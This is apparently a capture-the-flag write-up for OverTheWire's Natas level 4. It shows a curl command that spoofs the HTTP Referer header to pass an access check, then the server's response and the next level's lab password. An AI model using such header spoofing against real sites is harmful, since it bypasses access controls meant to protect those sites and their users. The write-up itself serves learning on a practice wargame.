# How to solve
We need to come from the `http://natas5.natas.labs.overthewire.org` to access the password contained on this level, so we need to modify the `Referer` parameter on the HTTP header to mask our origin
# Commands used
``` shell
curl -u natas4:JDrPnuZAKyl6MkiqQGFIddrqpvgOASth -H "Referer: http://natas5.natas.labs.overthewire.org/" http://natas4.natas.labs.overthewire.org/
```
and the output is:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas4", "pass": "JDrPnuZAKyl6MkiqQGFIddrqpvgOASth" };</script></head>
<body>
<h1>natas4</h1>
<div id="content">

Access granted. The password for natas5 is e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M
<br/>
<div id="viewsource"><a href="index.php">Refresh page</a></div>
</div>
</body>
</html>
```
# Password for the next level
e4z2Noy3oqwPJUWzJH0dseN67Cn1sy2M
